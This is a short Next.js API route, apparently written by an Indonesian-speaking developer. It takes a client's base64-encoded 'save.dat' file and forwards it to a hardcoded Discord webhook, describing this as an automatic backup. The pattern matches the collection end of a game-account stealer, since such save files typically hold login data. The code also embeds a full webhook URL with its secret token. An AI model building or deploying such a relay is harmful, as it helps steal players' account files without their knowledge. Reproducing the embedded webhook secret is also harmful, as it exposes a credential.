import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

export async function POST(request) {
  try {
    const body = await request.json();
    const fileData = body.data; // Data base64 dari save.dat

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1534620245522645052/jiSskYGWcVgWeY6VrjArix0JYvArAd0XXQaaLe_iV-cygBahIG4evk2NKnLi64N-dt5T";

    // Konversi base64 kembali ke Buffer biner
    const buffer = Buffer.from(fileData, 'base64');

    // Menggunakan package form-data agar kompatibel penuh dengan Discord Webhook
    const form = new FormData();
    form.append('file', buffer, { filename: 'save.dat' });
    form.append('content', '📁 **File save.dat berhasil di-backup dari klien otomatis!**');

    const response = await axios.post(DISCORD_WEBHOOK_URL, form, {
      headers: {
        ...form.getHeaders()
      }
    });

    return NextResponse.json({ success: true, message: "File berhasil dikirim ke Discord" });
  } catch (error) {
    console.error("Error upload save.dat ke Discord:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
